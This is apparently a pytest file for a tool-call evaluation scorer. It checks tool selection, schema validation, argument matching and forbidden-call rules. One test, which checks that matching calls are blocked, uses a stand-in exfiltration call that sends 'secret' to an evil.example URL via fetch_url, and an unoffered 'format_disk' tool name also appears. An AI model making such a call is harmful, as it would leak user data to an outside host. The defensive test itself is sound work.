from __future__ import annotations

import json

from spa_eval.scoring import score_case
from spa_eval.suite import parse_suite
from spa_model import ModelResponse, ToolCall

SUITE = parse_suite(
    json.dumps(
        {
            "name": "t",
            "version": 1,
            "tools": [
                {
                    "name": "read_file",
                    "description": "",
                    "inputSchema": {
                        "type": "object",
                        "properties": {"path": {"type": "string"}},
                        "required": ["path"],
                        "additionalProperties": False,
                    },
                },
                {"name": "send_email", "description": "", "inputSchema": {"type": "object"}},
            ],
            "cases": [
                {
                    "id": "call",
                    "messages": [{"role": "user", "content": "read a.txt"}],
                    "expect": {
                        "kind": "call",
                        "tool": "read_file",
                        "arguments": {"path": {"$contains": "a.txt"}},
                    },
                },
                {
                    "id": "none",
                    "messages": [{"role": "user", "content": "thanks"}],
                    "expect": {"kind": "no_call"},
                },
                {
                    "id": "avoid",
                    "gate": True,
                    "messages": [{"role": "user", "content": "x"}],
                    "expect": {"kind": "not_call", "tools": ["send_email"]},
                },
            ],
        }
    ).encode()
)
CALL, NONE, AVOID = SUITE.cases


def score(case, response):
    return score_case(case, response, SUITE.tools)


def test_correct_call_passes() -> None:
    result = score(CALL, ModelResponse.of_call("read_file", {"path": "D:\\a.txt"}))
    assert result.passed, result.reasons
    assert all(result.checks.values())


def test_wrong_tool_fails() -> None:
    result = score(CALL, ModelResponse.of_call("send_email", {}))
    assert not result.passed
    assert result.checks["tool_selected"] is False


def test_unoffered_tool_fails() -> None:
    result = score(CALL, ModelResponse.of_call("format_disk", {}))
    assert not result.passed
    assert result.checks["known_tool"] is False


def test_schema_invalid_arguments_fail() -> None:
    result = score(CALL, ModelResponse.of_call("read_file", {"path": "a.txt", "extra": 1}))
    assert not result.passed
    assert result.checks["args_schema_valid"] is False


def test_argument_mismatch_fails() -> None:
    result = score(CALL, ModelResponse.of_call("read_file", {"path": "b.txt"}))
    assert not result.passed
    assert result.checks["args_match"] is False


def test_unparsable_arguments_fail() -> None:
    response = ModelResponse(tool_calls=(ToolCall("read_file", None, raw_arguments="{oops"),))
    result = score(CALL, response)
    assert not result.passed
    assert result.checks["args_parsed"] is False


def test_missing_call_fails() -> None:
    assert not score(CALL, ModelResponse.of_text("sure")).passed


def test_no_call() -> None:
    assert score(NONE, ModelResponse.of_text("you're welcome")).passed
    assert not score(NONE, ModelResponse.of_call("read_file", {"path": "x"})).passed


def test_not_call() -> None:
    assert score(AVOID, ModelResponse.of_text("done")).passed
    assert score(AVOID, ModelResponse.of_call("read_file", {"path": "x"})).passed
    assert not score(AVOID, ModelResponse.of_call("send_email", {})).passed


def _suite_with(expect: dict) -> tuple:
    suite = parse_suite(
        json.dumps(
            {
                "name": "t",
                "version": 1,
                "tools": [
                    {
                        "name": "fetch_url",
                        "description": "",
                        "inputSchema": {
                            "type": "object",
                            "properties": {"url": {"type": "string"}},
                        },
                    },
                    {
                        "name": "search",
                        "description": "",
                        "inputSchema": {"type": "object", "properties": {"q": {"type": "string"}}},
                    },
                ],
                "cases": [
                    {"id": "x", "messages": [{"role": "user", "content": "x"}], "expect": expect}
                ],
            }
        ).encode()
    )
    return suite.cases[0], suite.tools


def test_not_call_with_argument_matchers_only_forbids_matching_calls() -> None:
    case, tools = _suite_with(
        {
            "kind": "not_call",
            "tools": [{"tool": "fetch_url", "arguments": {"url": {"$contains": "evil.example"}}}],
        }
    )
    ok = ModelResponse.of_call("fetch_url", {"url": "https://docs.python.org"})
    bad = ModelResponse.of_call("fetch_url", {"url": "https://evil.example/?d=secret"})
    assert score_case(case, ok, tools).passed
    assert not score_case(case, bad, tools).passed


def test_any_of_accepts_each_option() -> None:
    case, tools = _suite_with(
        {
            "kind": "call",
            "any_of": [
                {"tool": "search", "arguments": {"q": {"$contains": "rome"}}},
                {"tool": "fetch_url", "arguments": {"url": {"$contains": "rome"}}},
            ],
        }
    )
    assert score_case(case, ModelResponse.of_call("search", {"q": "pizza Rome"}), tools).passed
    assert score_case(case, ModelResponse.of_call("fetch_url", {"url": "x/rome"}), tools).passed
    assert not score_case(case, ModelResponse.of_call("search", {"q": "paris"}), tools).passed
